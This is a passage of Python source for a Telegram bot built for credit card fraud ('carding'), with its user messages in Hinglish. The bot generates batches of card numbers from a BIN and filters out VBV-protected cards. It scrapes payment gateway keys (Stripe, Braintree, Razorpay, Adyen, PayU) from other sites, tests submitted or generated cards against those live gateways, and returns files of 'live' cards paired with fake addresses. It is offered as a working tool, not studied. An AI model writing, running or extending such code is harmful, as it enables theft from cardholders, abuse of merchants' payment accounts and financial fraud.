        await q.edit_message_text(
            "🔍 *Check CC*\n\nCard bhejo:\n`4111111111111111|12|26|123`\n\n"
            "✅ Luhn check\n✅ BIN info + VBV\n✅ 5 Gateway check\n✅ Fake address",
            parse_mode="Markdown", reply_markup=back_kb(),
        )

    elif q.data == "menu_bulk":
        user_state[uid] = "awaiting_bulk"
        await q.edit_message_text(
            "📋 *Bulk Check*\n\n"
            "Multiple cards ek saath bhejo — har line ek card:\n\n"
            "`4111111111111111|12|26|123`\n"
            "`5500005555555559|11|27|456`\n"
            "`378282246310005|01|28|1234`\n\n"
            "Bot 1-by-1 sabka result dega 👇",
            parse_mode="Markdown", reply_markup=back_kb(),
        )

    elif q.data == "menu_gen":
        user_state[uid] = "awaiting_gen"
        await q.edit_message_text(
            "⚙️ *Generate BIN*\n\nBIN bhejo (min 6 digits):\n`414720`\n\n"
            "✅ Non-VBV filter\n✅ Stripe gateway check\n✅ Sirf pass wale file mein",
            parse_mode="Markdown", reply_markup=back_kb(),
        )

    elif q.data == "menu_auto":
        user_state[uid] = "awaiting_auto"
        await q.edit_message_text(
            "🤖 *Auto Mode*\n\nBIN bhejo — full pipeline:\n"
            "1️⃣ 1000 CCs generate\n2️⃣ Luhn check\n3️⃣ Non-VBV filter\n"
            "4️⃣ All gateways auto-scrape\n5️⃣ Live gateway check\n6️⃣ File mein sirf pass wale",
            parse_mode="Markdown", reply_markup=back_kb(),
        )

    elif q.data == "menu_scrape":
        await q.edit_message_text(
            "🔄 *More Scrape*\n\n"
            f"Extra {len(SCRAPE_TARGETS_EXTRA)} sites se sab gateway keys dhundhunga...",
            parse_mode="Markdown",
        )
        prog_msg = await q.message.reply_text("🔑 Shuru ho raha hun...")
        result   = await scrape_all_gateways(SCRAPE_TARGETS_EXTRA, progress_msg=prog_msg)
        keys     = result["keys"]
        fa       = result["found_at"]

        if keys:
            key_lines = []
            for gw_id, gw_label in GATEWAYS:
                if gw_id in keys:
                    key_lines.append(f"✅ `{gw_label}` — `{keys[gw_id][:20]}...`")
                else:
                    key_lines.append(f"❌ `{gw_label}` — Not found")
            await prog_msg.edit_text(
                f"🔑 *Gateway Keys Result*\n\n"
                f"Sites tried: `{result['tried']}`\n\n"
                + "\n".join(key_lines),
                parse_mode="Markdown", reply_markup=main_menu(),
            )
        else:
            await prog_msg.edit_text(
                f"❌ *Koi Gateway Key Nahi Mili*\n\nSites tried: `{result['tried']}`",
                parse_mode="Markdown", reply_markup=main_menu(),
            )

    elif q.data == "menu_help":
        await q.edit_message_text(
            "ℹ️ *Help*\n━━━━━━━━━━━━━━━━━━━━━\n"
            "🔍 *Check CC* — single card, full info + 5 gateways\n"
            "📋 *Bulk Check* — multiple cards, 1-by-1 result\n"
            "⚙️ *Generate* — BIN se 1000 CCs, filtered\n"
            "🤖 *Auto* — full pipeline\n"
            "🔄 *More Scrape* — extra sites se sab gateway keys\n"
            "━━━━━━━━━━━━━━━━━━━━━\n"
            "`/chk` `/bulk` `/gen <bin>` `/auto <bin>`\n\n"
            "**Gateways checked:**\n"
            "• Stripe • Braintree • Razorpay • Adyen • PayU",
            parse_mode="Markdown", reply_markup=back_kb(),
        )

# ─── Message Router ───────────────────────────────────────────────
async def message_router(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid   = update.effective_user.id
    text  = update.message.text.strip()
    state = user_state.get(uid)

    if state == "awaiting_chk":
        user_state.pop(uid, None)
        await do_check(update, text)
    elif state == "awaiting_bulk":
        user_state.pop(uid, None)
        await do_bulk_check(update, text)
    elif state in ("awaiting_gen", "awaiting_auto"):
        user_state.pop(uid, None)
        await do_gen(update, text)
    else:
        # auto-detect: multi-line = bulk, single valid CC = check
        cards = parse_bulk_cc_input(text)
        if len(cards) > 1:
            await do_bulk_check(update, text)
        elif len(cards) == 1:
            await do_check(update, text)
        else:
            await update.message.reply_text("❓ /start bhejo.", reply_markup=main_menu())

# ─── Check Single CC ──────────────────────────────────────────────
async def do_check(update: Update, text: str):
    parsed = parse_cc_input(text)
    if not parsed:
        await update.message.reply_text("❌ Format galat.\n`CC|MM|YY|CVV`", parse_mode="Markdown")
        return

    msg = await update.message.reply_text("🔍 Checking...", parse_mode="Markdown")

    # run BIN lookup + luhn in parallel
    luhn     = luhn_check(parsed["card"])
    bin_data = await bin_lookup(parsed["card"])

    # scrape keys if none cached
    if not any(cached_keys.values()):
        await msg.edit_text("🔑 Gateway keys dhundh raha hun...", parse_mode="Markdown")
        await scrape_all_gateways(SCRAPE_TARGETS_DEFAULT)

    await msg.edit_text("🌐 Gateway checks chal rahe hain (5 gateways)...", parse_mode="Markdown")
    gw_text = await run_gateway_checks(parsed)

    country_code = bin_data.get("country", {}).get("alpha2", "US")
    addr = fake_address(country_code)

    result = build_result(parsed, luhn, bin_data, gateway_text=gw_text, addr=addr)
    await msg.edit_text(result, parse_mode="Markdown", reply_markup=main_menu())

# ─── Bulk CC Check ────────────────────────────────────────────────
async def do_bulk_check(update: Update, text: str):
    cards = parse_bulk_cc_input(text)
    if not cards:
        await update.message.reply_text("❌ Koi valid card nahi mila.\n`CC|MM|YY|CVV` format use karo.", parse_mode="Markdown")
        return
    if len(cards) > 50:
        await update.message.reply_text(
            f"⚠️ Max 50 cards ek saath.\nTumne `{len(cards)}` bheje — sirf pehle 50 check hounge.",
            parse_mode="Markdown",
        )
        cards = cards[:50]

    header_msg = await update.message.reply_text(
        f"📋 *Bulk Check Started*\n\n"
        f"Cards: `{len(cards)}`\n"
        f"Status: preparing...",
        parse_mode="Markdown",
    )

    # pre-scrape gateway keys if needed
    if not any(cached_keys.values()):
        await header_msg.edit_text(
            f"📋 *Bulk Check*\n\nCards: `{len(cards)}`\n🔑 Gateway keys dhundh raha hun...",
            parse_mode="Markdown",
        )
        await scrape_all_gateways(SCRAPE_TARGETS_DEFAULT)

    await header_msg.edit_text(
        f"📋 *Bulk Check*\n\nCards: `{len(cards)}`\n"
        f"Keys cached: `{', '.join(k for k,v in cached_keys.items() if v) or 'none'}`\n"
        f"Processing 1-by-1 neeche 👇",
        parse_mode="Markdown",
    )

    live_count    = 0
    dead_count    = 0
    unknown_count = 0

    for idx, parsed in enumerate(cards, 1):
        card_short = f"{parsed['card'][:6]}...{parsed['card'][-4:]}"
        # BIN lookup + luhn
        luhn      = luhn_check(parsed["card"])
        bin_data  = await bin_lookup(parsed["card"])
        gw_text   = await run_gateway_checks(parsed)

        # count live/dead from gateway results
        if "✅" in gw_text:
            live_count += 1
            status_icon = "✅ LIVE"
        elif "❌" in gw_text and "✅" not in gw_text:
            dead_count += 1
            status_icon = "❌ DEAD"
        else:
            unknown_count += 1
            status_icon = "⚠️ UNKNOWN"

        country_code = bin_data.get("country", {}).get("alpha2", "US")
        addr         = fake_address(country_code)
        result_text  = (
            f"[{idx}/{len(cards)}] *{status_icon}*\n"
            + build_result(parsed, luhn, bin_data, gateway_text=gw_text, addr=addr)
        )

        await update.message.reply_text(result_text, parse_mode="Markdown")

        # small delay between cards
        if idx < len(cards):
            await asyncio.sleep(0.5)

    # final summary
    await update.message.reply_text(
        f"📊 *Bulk Check Summary*\n\n"
        f"Total:   `{len(cards)}`\n"
        f"✅ Live:    `{live_count}`\n"
        f"❌ Dead:    `{dead_count}`\n"
        f"⚠️ Unknown: `{unknown_count}`",
        parse_mode="Markdown",
        reply_markup=main_menu(),
    )

# ─── Auto Gen + Filter + Gateway ──────────────────────────────────
async def do_gen(update: Update, raw_bin: str):
    if not raw_bin.isdigit() or len(raw_bin) < 6:
        await update.message.reply_text("❌ BIN min 6 digits ka hona chahiye.")
        return

    msg = await update.message.reply_text(
        f"1️⃣ BIN `{raw_bin}` se 1000 CCs generate ho rahi hain...",
        parse_mode="Markdown",
    )
    batch = generate_batch(raw_bin, 1000)

    await msg.edit_text("2️⃣ Luhn check chal raha hai...", parse_mode="Markdown")
    luhn_valid = [c for c in batch if luhn_check(c["card"])]

    await msg.edit_text("3️⃣ BIN lookup + Non-VBV filter...", parse_mode="Markdown")
    bin_data   = await bin_lookup(raw_bin)
    vbv_status = check_vbv(raw_bin + "0" * 10, bin_data)

    scheme       = bin_data.get("scheme", "?").upper()
    card_type    = bin_data.get("type", "?").capitalize()
    bank_name    = bin_data.get("bank", {}).get("name", "?")
    country_name = bin_data.get("country", {}).get("name", "?")
    country_flag = bin_data.get("country", {}).get("emoji", "")

    if vbv_status == "vbv":
        await msg.edit_text(
            f"❌ BIN `{raw_bin}` VBV hai.\nNon-VBV BIN use karo — koi file nahi bhejenge.",
            parse_mode="Markdown", reply_markup=main_menu(),
        )
        return

    non_vbv_cards = luhn_valid

    # Step 4 — scrape all gateways
    await msg.edit_text(
        f"4️⃣ Gateway keys dhundh raha hun...\n(`{len(SCRAPE_TARGETS_DEFAULT)}` sites try karunga)",
        parse_mode="Markdown",
    )

    if cached_keys:
        pk_key = cached_keys.get("stripe")
    else:
        result = await scrape_all_gateways(SCRAPE_TARGETS_DEFAULT, progress_msg=msg)
        pk_key = result["keys"].get("stripe")

    keys_found = [gw for gw, v in cached_keys.items() if v]
    key_status = f"✅ Found: `{'`, `'.join(keys_found)}`" if keys_found else "❌ Nahi Mili — Gateway check nahi hoga"

    # Step 5 — Stripe gateway check (primary for gen/auto)
    live_cards = []
    if pk_key:
        await msg.edit_text(
            f"5️⃣ Gateway check chal raha hai...\nCards: `{len(non_vbv_cards)}`",
            parse_mode="Markdown",
        )
        semaphore = asyncio.Semaphore(10)

        async def check_one(session: aiohttp.ClientSession, card: dict):
            async with semaphore:
                result = await gw_stripe(session, card)
                if result["status"] == "live":
                    live_cards.append({**card, "gateway_msg": result["msg"]})
                await asyncio.sleep(0.1)

        async with aiohttp.ClientSession() as session:
            tasks      = [check_one(session, c) for c in non_vbv_cards]
            chunk_size = 50
            for i in range(0, len(tasks), chunk_size):
                await asyncio.gather(*tasks[i:i + chunk_size])
                try:
                    await msg.edit_text(
                        f"5️⃣ Gateway checking...\n"
                        f"`{min(i+chunk_size, len(tasks))}/{len(tasks)}` done\n"
                        f"Live: `{len(live_cards)}`",
                        parse_mode="Markdown",
                    )
                except Exception:
                    pass
    else:
        live_cards = non_vbv_cards
        for c in live_cards:
            c["gateway_msg"] = "No Gateway Check"

    # Build file
    country_code = bin_data.get("country", {}).get("alpha2", "US")
    gateway_used = f"Yes ({', '.join(keys_found)})" if keys_found else "No — keys nahi mili"
    file_lines   = [
        f"# BIN: {raw_bin}",
        f"# {scheme} | {card_type} | {bank_name}",
        f"# {country_flag} {country_name}",
        f"# VBV: {vbv_label(vbv_status)}",
        f"# Gateways Used: {gateway_used}",
        f"# Total Generated: {len(batch)}",
        f"# Non-VBV: {len(non_vbv_cards)}",
        f"# Live / Saved: {len(live_cards)}",
        f"# Format: CC|MM|YY|CVV|STATUS|NAME|ADDRESS|CITY|STATE|ZIP|PHONE",
        "",
    ]
    for c in live_cards:
        addr = fake_address(country_code)
        file_lines.append(
            f"{c['card']}|{c['month']}|{c['year']}|{c['cvv']}"
            f"|{c.get('gateway_msg','')}"
            f"|{addr['name']}|{addr['address']}|{addr['city']}|{addr['state']}|{addr['zip']}|{addr['phone']}"
        )

    file_obj      = BytesIO("\n".join(file_lines).encode())
    file_obj.name = f"live_{raw_bin}.txt"

    summary = (
        f"✅ *Done! BIN `{raw_bin}`*\n\n"
        f"💳 {scheme} | {card_type}\n"
        f"🏦 {bank_name}\n"
        f"🌍 {country_flag} {country_name}\n"
        f"🛡 {vbv_label(vbv_status)}\n\n"
        f"🔑 *Gateways:* {key_status}\n\n"
        f"📊 *Results:*\n"
        f"Generated: `{len(batch)}`\n"
        f"Non-VBV: `{len(non_vbv_cards)}`\n"
        f"{'✅ Live' if pk_key else '📁 Saved (No Gateway)'}: `{len(live_cards)}`"
    )

    await msg.delete()
    await update.message.reply_text(summary, parse_mode="Markdown", reply_markup=main_menu())
    await update.message.reply_document(
        document=file_obj,
        filename=f"live_{raw_bin}.txt",
        caption=(
            f"✅ {len(live_cards)} live CCs | BIN: {raw_bin} | Fake addr included"
            if pk_key else
            f"⚠️ {len(live_cards)} Non-VBV CCs | BIN: {raw_bin} | Gateway check nahi hua"
        ),
    )

# ─── Commands ─────────────────────────────────────────────────────
async def cmd_chk(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    text = " ".join(ctx.args).strip() if ctx.args else ""
    if text:
        await do_check(update, text)
    else:
        user_state[update.effective_user.id] = "awaiting_chk"
        await update.message.reply_text("🔍 Card bhejo:", reply_markup=back_kb())

async def cmd_bulk(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    # /bulk followed by multiline in next message, or inline with \n
    text = " ".join(ctx.args).strip() if ctx.args else ""
    if text:
        await do_bulk_check(update, text)
    else:
        user_state[update.effective_user.id] = "awaiting_bulk"
        await update.message.reply_text(
            "📋 Multiple cards ek saath bhejo (har line ek card):", reply_markup=back_kb()
        )

async def cmd_gen(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    raw_bin = ctx.args[0].strip() if ctx.args else ""
    if raw_bin:
        await do_gen(update, raw_bin)
    else:
        user_state[update.effective_user.id] = "awaiting_gen"
        await update.message.reply_text("⚙️ BIN bhejo:", reply_markup=back_kb())

async def cmd_auto(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    raw_bin = ctx.args[0].strip() if ctx.args else ""
    if raw_bin:
        await do_gen(update, raw_bin)
    else:
        user_state[update.effective_user.id] = "awaiting_auto"
        await update.message.reply_text("🤖 BIN bhejo:", reply_markup=back_kb())

# ─── Main ─────────────────────────────────────────────────────────
def main():
    app = ApplicationBuilder().token(BOT_TOKEN).build()
    app.add_handler(CommandHandler("start", start))
    app.add_handler(CommandHandler("help",  start))
    app.add_handler(CommandHandler("chk",   cmd_chk))
    app.add_handler(CommandHandler("bulk",  cmd_bulk))
    app.add_handler(CommandHandler("gen",   cmd_gen))
    app.add_handler(CommandHandler("auto",  cmd_auto))
    app.add_handler(CallbackQueryHandler(button_handler))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, message_router))
    print("Bot running — v2")
    app.run_polling()

if __name__ == "__main__":
    main()
